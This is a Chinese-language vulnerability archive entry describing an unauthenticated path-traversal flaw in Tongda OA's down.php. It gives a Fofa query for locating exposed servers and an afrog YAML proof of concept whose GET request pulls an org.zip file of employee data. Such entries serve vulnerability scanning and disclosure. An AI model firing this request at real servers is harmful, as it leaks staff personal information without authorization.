---
title: 'tongda-down-php-unauthorized-access: 通达OA down.php存在未授权访问漏洞'
cve: ''
severity: 高危
type: ''
vendor: 通达
product: 通达OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-down-php-unauthorized-access.yaml
biupoc_url: https://poc.biu.life/ti/NoS87VVGfCyiIexpW6OTkgzYmdAQMPNjvP32ALubtVE_fTFWb6QaHX09KFmdZjIlNMHy7HK0gYa-QZX7PWtlNNgGhXe4_SxTQvFZsdsTjVcPJTvrlPUKZSYJwjejMwLa4dbvbl8eRkc8
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20down.php%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2690348.html
- https://cn-sec.com/archives/2258835.html
- https://github.com/fliggyaa/fscanpoc
- https://blog.csdn.net/fushuang333/article/details/135430945
- https://cloud.baidu.com/article/2831485
- https://cn-sec.com/archives/2228527.html
---

# tongda-down-php-unauthorized-access: 通达OA down.php存在未授权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NoS87VVGfCyiIexpW6OTkgzYmdAQMPNjvP32ALubtVE_fTFWb6QaHX09KFmdZjIlNMHy7HK0gYa-QZX7PWtlNNgGhXe4_SxTQvFZsdsTjVcPJTvrlPUKZSYJwjejMwLa4dbvbl8eRkc8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：通达OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

通达OA（Office Anywhere网络智能办公系统） inc/package/down.php 接口存在未授权访问漏洞，通过此漏洞攻击者构造特殊链接，下载敏感文件，获取企业员工个人信息。Fofa: app="TDXK-通达OA"

## PoC

```yaml
id: tongda-down-php-unauthorized-access

info:
  name: 通达OA down.php存在未授权访问漏洞
  author: Y3y1ng
  severity: high
  verified: true
  description: |-
    通达OA（Office Anywhere网络智能办公系统） inc/package/down.php 接口存在未授权访问漏洞，通过此漏洞攻击者构造特殊链接，下载敏感文件，获取企业员工个人信息。
    Fofa: app="TDXK-通达OA"
  reference:
    - https://mp.weixin.qq.com/s/YiPk8YRzgLEdwVWA-F-4XA
  tags: tongda
  created: 2023/12/04
rules:
  r0:
    request:
      method: GET
      path: /inc/package/down.php?id=../../../cache/org
    expression: |
      response.status == 200 && 
      response.raw_header.bcontains(b'org.zip')
expression: r0()
```

独立文件：[`pocs/2025/2025_tongda-down-php-unauthorized-access-通达oa-down-php存在未授权访问漏洞.yaml`](../../pocs/2025/2025_tongda-down-php-unauthorized-access-通达oa-down-php存在未授权访问漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-down-php-unauthorized-access.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20down.php%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2690348.html
- https://cn-sec.com/archives/2258835.html
- https://github.com/fliggyaa/fscanpoc
- https://blog.csdn.net/fushuang333/article/details/135430945
- https://cloud.baidu.com/article/2831485
- https://cn-sec.com/archives/2228527.html
